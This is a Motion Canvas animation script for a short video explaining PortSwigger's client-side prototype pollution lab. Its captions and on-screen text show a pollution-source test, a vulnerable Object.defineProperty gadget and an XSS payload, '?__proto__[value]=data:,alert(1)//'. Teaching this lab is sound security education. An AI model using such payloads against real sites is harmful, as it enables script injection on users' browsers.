// SHORT 04 — THE LAB: ONE MISSING DESCRIPTOR.
// Vertical re-stage of master scene 03 / shot 8 (span 329.300 + 79.367 s).
// TEMPLATE v2: URL strip, console, gadget panel, verdict — 30px+ type.
import { Node, Rect, Txt, makeScene2D } from "@motion-canvas/2d";
import {
  all,
  createRef,
  createSignal,
  easeOutBack,
  easeOutCubic,
  type ThreadGenerator,
} from "@motion-canvas/core";
import { C, CaptionRail, Chip, FA, MONO, ShortBackdrop, ShotRunner, Stamp, pacer, typeText } from "../components";

const D: Record<string, number> = { "0": 79.36666666666666 };

const CAPS: Record<string, string> = {
  "0": "Let's run PortSwigger's Client-side prototype pollution via browser APIs lab. Step one: test the query string by appending ? __proto__ bracket foo equals bar, then check Object.prototype.foo in DevTools Console. It returns bar, confirming a pollution source. Step two: read the page scripts for gadgets. A script defines config and tries to lock transport_url using Object.defineProperty with configurable false and writable false, then appends a script tag if transport_url is set. Here is the trap: Object.defineProperty takes a descriptor object as its third argument. Because the developer omitted an explicit value key on that descriptor, the browser looks up value along The Lookup Chain on Object.prototype. Step three: load ? __proto__ bracket value equals data colon comma alert one. DefineProperty inherits that data URL, assigns transport_url, executes the script, and solves the lab.",
};

export default makeScene2D(function* (view) {
  const clock = createSignal(0);
  const cap = new CaptionRail();
  const w0 = createRef<Node>();
  const url0 = createRef<Node>();
  const urlSuffix0 = createRef<Txt>();
  const console0 = createRef<Node>();
  const consoleOut0 = createRef<Txt>();
  const gadget0 = createRef<Node>();
  const descBox0 = createRef<Rect>();
  const code0 = [createRef<Txt>(), createRef<Txt>(), createRef<Txt>(), createRef<Txt>(), createRef<Txt>(), createRef<Txt>()];
  const step0 = createRef<Node>();
  const step1 = createRef<Node>();
  const result0 = createRef<Node>();
  const stamp0 = createRef<Node>();
  const flash0 = createRef<Rect>();

  view.add(
    <>
      <ShortBackdrop tag="The lab" index="04 / 05" />
      <Node ref={w0} opacity={0}>
        <Node ref={url0} y={-690}>
          <Rect width={980} height={120} fill={C.panel} stroke={C.coral} lineWidth={2.5}>
            <Txt text="http://shop.example/my-account" fill={C.muted} fontFamily={MONO} fontSize={26} x={-460} offsetX={-1} y={-32} />
            <Txt ref={urlSuffix0} text="" fill={C.coral} fontFamily={MONO} fontSize={30} fontWeight={700} x={-460} offsetX={-1} y={24} />
          </Rect>
        </Node>

        <Node ref={console0} y={-430} opacity={0}>
          <Rect width={980} height={280} fill={C.panel} stroke={C.rule} lineWidth={2}>
            <Txt text={`${FA.terminal}  DEVTOOLS · CONSOLE`} fill={C.muted} fontFamily={MONO} fontSize={28} letterSpacing={2} x={-460} offsetX={-1} y={-110} />
            <Txt ref={consoleOut0} text="" fill={C.mintSoft} fontFamily={MONO} fontSize={30} lineHeight={44} x={-460} offsetX={-1} textAlign="left" width={920} y={-50} />
          </Rect>
        </Node>

        <Node ref={gadget0} y={-30} opacity={0}>
          <Rect width={980} height={360} fill={C.panel} stroke={C.coral} lineWidth={2.5}>
            <Txt text={`${FA.fileCode}  PAGE SCRIPT · GADGET`} fill={C.coral} fontFamily={MONO} fontSize={28} letterSpacing={2} x={-460} offsetX={-1} y={-140} />
            <Rect width={940} height={2} x={0} y={-112} fill={C.rule} />
            <Rect ref={descBox0} width={930} height={150} x={-6} y={20} fill={"#F0786E22"} stroke={C.coral} lineWidth={2} opacity={0} />
            <Txt ref={code0[0]} text="const cfg = {};" fill={C.ink} fontFamily={MONO} fontSize={30} x={-450} offsetX={-1} y={-72} />
            <Txt ref={code0[1]} text="Object.defineProperty(cfg, 'transport_url', {" fill={C.ink} fontFamily={MONO} fontSize={30} x={-450} offsetX={-1} y={-28} />
            <Txt ref={code0[2]} text="  configurable: false, writable: false" fill={C.coral} fontFamily={MONO} fontSize={30} fontWeight={700} x={-450} offsetX={-1} y={16} />
            <Txt ref={code0[3]} text="});   // no explicit value key" fill={C.muted} fontFamily={MONO} fontSize={30} x={-450} offsetX={-1} y={60} />
            <Txt ref={code0[4]} text="if (cfg.transport_url) load(cfg.transport_url);" fill={C.ink} fontFamily={MONO} fontSize={30} x={-450} offsetX={-1} y={112} />
          </Rect>
        </Node>

        <Node ref={step0} y={240} opacity={0}>
          <Chip text="step 1 · pollution source confirmed" color={C.mint} size={30} />
        </Node>
        <Node ref={step1} y={240} opacity={0}>
          <Chip text="step 2 · the descriptor never set value" color={C.amber} size={30} />
        </Node>

        <Node ref={result0} y={400} opacity={0}>
          <Rect width={980} height={200} fill={C.panel} stroke={C.coral} lineWidth={3}>
            <Txt text="value is inherited, not set" fill={C.coral} fontFamily={MONO} fontSize={30} fontWeight={800} letterSpacing={2} y={-58} />
            <Txt text="transport_url = data:,alert(1)//" fill={C.ink} fontFamily={MONO} fontSize={30} y={-4} />
            <Txt text="defineProperty assigns it → the script tag runs" fill={C.muted} fontFamily={MONO} fontSize={30} y={52} />
          </Rect>
        </Node>
        <Node y={580}>
          <Stamp ref={stamp0} text="LAB SOLVED" color={C.mint} size={32} rotate={-6} />
        </Node>
        <Rect ref={flash0} width={1080} height={1920} fill={C.ink} opacity={0} />
      </Node>
      {cap}
    </>,
  );

  const shots = new ShotRunner(cap, clock, D, CAPS);
  yield* shots.run(
    "0",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["0"]);
      yield* w0().opacity(1, 0.45, easeOutCubic);
      console0().opacity(0);
      gadget0().opacity(0);
      step0().opacity(0);
      step1().opacity(0);
      result0().opacity(0);
      descBox0().opacity(0);
      for (let i = 0; i < 5; i++) code0[i]().opacity(0);

      // step one — append the query string, read it back in the console
      yield* p.at(0.03);
      yield* typeText(urlSuffix0(), "?__proto__[foo]=bar", 30);
      yield* p.at(0.11);
      yield* console0().opacity(1, 0.4, easeOutCubic);
      yield* p.at(0.14);
      yield* typeText(consoleOut0(), '({}).foo            ->  "bar"\nObject.prototype.foo ->  "bar"\n// inherited, not own', 46);
      yield* p.at(0.24);
      yield* step0().opacity(1, 0.34, easeOutCubic);

      // step two — the gadget that reads transport_url through the descriptor
      yield* p.at(0.32);
      yield* gadget0().opacity(1, 0.4, easeOutCubic);
      for (let i = 0; i < 5; i++) code0[i]().opacity(0);
      yield* p.at(0.34);
      for (let i = 0; i < 5; i++) yield* code0[i]().opacity(1, 0.18, easeOutCubic);
      yield* p.at(0.5);
      yield* all(descBox0().opacity(1, 0.4, easeOutCubic), step0().opacity(0, 0.3));
      step1().opacity(1);

      // step three — the inherited value becomes transport_url
      yield* p.at(0.62);
      urlSuffix0().text("");
      yield* typeText(urlSuffix0(), "?__proto__[value]=data:,alert(1)//", 34);
      yield* p.at(0.74);
      flash0().opacity(0.1);
      yield* all(
        flash0().opacity(0, 0.3),
        result0().opacity(1, 0.4, easeOutCubic),
        result0().position.y(430, 0.4, easeOutCubic).to(400, 0.2),
      );
      yield* p.at(0.86);
      yield* all(stamp0().opacity(1, 0.35, easeOutBack), stamp0().scale(1.12, 0.3, easeOutBack));
      yield* stamp0().scale(1, 0.2);
      yield* p.at(0.92);
      yield* descBox0().lineWidth(4, 0.4).to(2, 0.4);
      yield* p.end();
    })(),
    w0(),
  );
});
